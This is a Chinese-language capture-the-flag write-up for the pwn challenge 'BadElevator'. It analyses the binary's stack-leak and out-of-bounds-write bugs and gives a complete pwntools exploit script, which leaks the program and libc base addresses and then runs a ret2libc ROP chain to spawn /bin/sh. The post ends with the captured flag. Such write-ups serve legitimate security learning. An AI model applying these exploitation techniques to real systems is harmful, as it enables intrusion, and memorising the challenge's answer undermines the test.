---
title: "BadElevator"
date: 2026-12-20
weight: 4
tags:
  - "Geek2026"
  - "Pwn"
  - "week1"
  - "中等"
  - "ret2libc"
link: https://www.ctfplus.cn/problem-detail/2130585369610031104/description?problemBankId=2130585360722300928
---
1. 使用`die`打开文件，可知使用`AMD64`架构，未加壳；
2. 使用`checksec`检查保护，可知`Stack Canary`、`NX`、`PIE`均开启，`RELRO`部分开启。
	<img src="img-01.png" alt="" loading="lazy">
3. `IDA`静态分析：
		<img src="img-02.png" alt="" width="357" loading="lazy">
		<img src="img-03.png" alt="" width="361" loading="lazy">
	1. 首先打印`== Bad Elevator ==`，随后进入循环；
	2. 打印`FLOOR + 层数`；
	3. 进入`print_state()`函数，若变量`state`的值为`0`、`1`、`2`、`3`、`4`，则程序分别输出`IDLE`、`MOVING`、`DOOR_OPEN`、`MAINT`、`FAULT`，否则打印`?`；
	4. 随后打印换行符和`>`提示输入，输入长度限制为`32`，缓冲区大小为`40`，并判断是否正常输入（返回值不小于`0`）；
	5. `xor_cmp()`函数作用是将字符串逐字符与`0x2A`异或后再与目标字符串对比；
	6. 输入判断：
			<img src="img-04.png" alt="" width="325" loading="lazy">
		- `input`加密后为`IKFF`（原文`call`）：执行`handle_call()`函数；
		- `input`加密后为`HEKXN`（原文`board`）：执行`handle_board()`函数；
		- `input`加密后为`Y^K^_Y`（原文`status`）：执行`handle_status()`函数；
		- `input`加密后为`ORC^`（原文`exit`）：`return 0`；
		- 若变量`state`的值为`4`且`input`加密后为`GKCD^`（原文`maint`）：执行`enter_maint()`函数；
		- 否则打印`?`；
	7. 函数分析：
		1. `handle_call()`（处理呼叫）：
			- 打印`floor> `提示输入；
			- 读取输入并存入缓冲区（缓冲区大于输入长度限制）；
			- 取输入中第一个的整数存入变量`num`；
			- 若该数字在`-3~20`范围内，则把变量`target`和`floor`赋值为该数字、将`state`修改为`0`（对应状态码`IDLE`，闲置），并输出到达该楼层；
			- 否则把变量`fault_code`赋值为该数字、将`state`修改为`4`（对应状态码`FAULT`，错误），并输出`!! HARD FAULT: out of range floor`；
		2. `handle_board()`（处理搭乘）：
			- 打印`target floor> `提示输入；
			- 读取输入并存入缓冲区（缓冲区大于输入长度限制）；
			- 取输入中第一个的整数存入变量`num`；
			- 判断`state`数值：
				- 若`state == 4`，则打印`!! elevator in FAULT state`；
				- 否则把变量`target`赋值为`num`、变量`passengers`自增`1`，并打印"将去往`num`楼层"；
		3. `handle_status()`（处理状态）：
			- 首先判断变量`door_state`；
				- 若为`0`，则将`door_state_ch`赋值为`closed`;
				- 否则将`door_state_ch`赋值为`open`；
			- 随后打印`floor`、`target`、`passengers`、`door_state_ch`四个变量的值和`print_state()`函数的返回值；
			- 判断`state`是否为`4`（`4`对应状态码为`FAULT`，错误），若为`4`，则打印`fault_code`错误码；
		4. `enter_maint()`（进入维护）：
			- 将`state`修改为`3`（对应状态码`MAINT`，维护）；
			- 打印`maint> `提示输入；
			- 读取输入并存入缓冲区（缓冲区大于输入长度限制）；
			- 输入判断：
				- `input`加密后为`FEM`（原文`log`）：执行`show_log()`函数；
				- `input`加密后为`XOH_CFN`（原文`rebuild`）：执行`rebuild_map()`函数；
				- `input`加密后为`HKIA`（原文`back`）：将`state`修改为`4`并返回；
				- 否则输出`?`；
			- 函数分析：
				- `show_log()`（展示日志）：读取输入存入缓冲区（缓冲区等于输入长度限制），而后从缓冲区读取并打印`0x38`个字节（比缓冲区大`0x38 - 0x20 = 0x18`字节，可用于泄露`saved_rbp`等；
				- `rebuild_map()`：
					- 三次输入验证：
						1. `floor count`：`(0, 64]`；
						2. `write offset`：`(-∞, 0x80]`；
						3. `write length`：`(0, 768]`；
					- 核心代码及漏洞点：
						- `v7 = v3`（`v7`是指向`v3`的指针变量）之前的代码均为编译器栈探针操作（根据`count`分配大小）；
						- 打印`map data> `提示输入；
						- 读入最大长度为`length`的数据并写入`v3`缓冲区，写入的起始位置为`v3 - v0 + offset`；
						- 漏洞点：`v7`实际写入的起始位置是`v3 - v0 + offset`，而`v3`位于`rbp - 0x50`处，只要`v3 - v0 + offset + length`大小达到`0x50 + 0x10`即可覆盖`saved_rbp`和返回地址，但是此处存在`canary`，~~需要先泄露`canary`的值~~；
						- **纠正**：`canary`的值没有泄露点，但可以通过`offset - v0 = 0x50`绕过`canary`仅覆盖`saved_rbp`；
4. 漏洞利用：
	1. 泄露程序基址：
		1. 在程序打印`> `后输入`call`跳转到`handle_call()`函数；
		2. 在程序打印`floor> `后输入`25`或其他不合法数，使得`state`被修改为`4`；
		3. 第二次打印`> `，输入`maint`跳转到`enter_maint()`函数；
		4. 在程序打印`maint> `后输入`log`跳转到`show_log()`函数；
		5. 在程序打印`log index> `后输入`1~11`个字符；
		6. 接收程序输出的`0x38`字节的后`0x18`字节，包含`saved_rbp`（前`8`字节）和返回地址（中间`8`字节）；
		7. 根据返回地址和代码段相对地址即可计算程序基址，进而计算其他函数地址；
	2. 泄露`libc`基址：
		1. 在程序打印`maint> `后输入`rebuild`跳转到`rebuild_map()`函数；
		2. 在程序打印`floor count> `后输入`1`（此时`v0`大小为`0x10`）；
		3. 在程序打印`write offset> `后输入`0x60, 即96`（`offset  = v0 + 0x50`）；
		4. 在程序打印`write length> `后输入`0x30, 即48`；
		5. `payload`构造：`payload_1 = p64(0xdeedbeef) + p64(ret_addr) + p64(gadget_addr) + p64(read_got_addr) + p64(puts_plt_addr) + p64(main_addr)`（`payload`会覆盖`enter_maint()`的部分栈帧空间（主要是`_BYTE input`），直接返回`enter_maint()`大概率会崩溃）；
		6. 在程序打印`map data> `后输入`payload_1`；
		7. 读取输出，得到`read_addr`，进而计算`libc_base = read_addr - read_offset`；
	3. `ret2libc`：
		1. 计算`system()`函数地址：`system_addr = system_offset + libc_base`；
		2. 计算`/bin/sh`字符串地址：`binsh_addr = binsh_offset + libc_base`；
		3. 在程序打印`> `后输入`call`跳转到`handle_call()`函数；
		4. 在程序打印`floor> `后输入`25`或其他不合法数，使得`state`被修改为`4`；
		5. 第二次打印`> `，输入`maint`跳转到`enter_maint()`函数；
		6. 在程序打印`maint> `后输入`rebuild`跳转到`rebuild_map()`函数；
		7. 在程序打印`floor count> `后输入`1`（此时`v0`大小为`0x10`）；
		8. 在程序打印`write offset> `后输入`0x60, 即96`（`offset  = v0 + 0x50`）；
		9. 在程序打印`write length> `后输入`0x28, 即40`；
		10. `payload`构造：`payload_2 = p64(ret_addr) + p64(gadget_addr) + p64(binsh_addr) + p64(ret_addr) + p64(system_addr)`；
		11. 在程序打印`map data> `后输入`payload_2`；
	4. 完整`exp`：
		```python
		from pwn import *  
		  
		context.arch = 'amd64'  
		context.log_level = 'debug'  
		context.os = 'linux'  
		  
		io = process(['./ld-linux-x86-64.so.2', '--library-path', '.', './chall'])  
		# io = remote("nc1.ctfplus.cn", )  
		  
		elf = ELF('./chall')  
		libc = ELF('./libc.so.6')  
		  
		main_offset = 0x001CC8  
		gadget_offset = 0x0012D9 # pop rdi; ret  
		ret_offset = 0x00101A  
		leave_ret_offset = 0x0012D7 #leave; ret  
		log_ret_offset = 0x0019D4  
		read_offset = libc.sym['read']  
		system_offset = libc.sym['system']  
		binsh_offset = libc.search(b'/bin/sh').__next__()  
		read_got_offset = elf.got['read']  
		puts_plt_offset = elf.plt['puts']  
		  
		# 泄露程序基址  
		io.sendlineafter(b'> ', b'call')  
		io.sendlineafter(b'floor> ', b'25')  
		io.sendlineafter(b'> ', b'maint')  
		io.sendlineafter(b'maint> ', b'log')  
		io.sendlineafter(b'log index> ', b'deedbeef')  
		  
		io.recvuntil(b'log entry: ')  
		out = io.recvn(0x38)  
		return_addr = u64(out[0x28:0x30])  
		  
		elf_base_addr = return_addr - log_ret_offset # 程序基址  
		main_addr = elf_base_addr + main_offset  
		gadget_addr = elf_base_addr + gadget_offset  
		ret_addr = elf_base_addr + ret_offset  
		read_got_addr = elf_base_addr + read_got_offset  
		puts_plt_addr = elf_base_addr + puts_plt_offset  
		  
		# 泄露libc基址  
		io.sendlineafter(b'maint> ', b'rebuild')  
		io.sendlineafter(b'floor count> ', b'1')  
		io.sendlineafter(b'write offset> ', b'96')  
		io.sendlineafter(b'write length> ', b'48')  
		  
		payload_1 = p64(0xdeedbeef) + p64(ret_addr) + p64(gadget_addr) + p64(read_got_addr) + p64(puts_plt_addr) + p64(main_addr)  
		  
		io.sendafter(b'map data> ', payload_1)  
		  
		  
		leak_addr = u64(io.recvn(7)[:-1].ljust(8, b'\x00'))  
		libc_base_addr = leak_addr - read_offset  
		  
		system_addr = libc_base_addr + system_offset  
		binsh_addr = libc_base_addr + binsh_offset  
		  
		# ret2libc  
		io.sendlineafter(b'> ', b'call')  
		io.sendlineafter(b'floor> ', b'25')  
		io.sendlineafter(b'> ', b'maint')  
		io.sendlineafter(b'maint> ', b'rebuild')  
		io.sendlineafter(b'floor count> ', b'1')  
		io.sendlineafter(b'write offset> ', b'96')  
		io.sendlineafter(b'write length> ', b'40')  
		  
		payload_2 = p64(ret_addr) + p64(gadget_addr) + p64(binsh_addr) + p64(ret_addr) + p64(system_addr)  
		  
		io.sendafter(b'map data> ', payload_2)  
		  
		io.interactive()
		```
	- 进入交互模式，成功获取`flag`：`SYC{3fab8073-7fa1-4601-a43f-800b0979c827}`
		<img src="img-05.png" alt="" loading="lazy">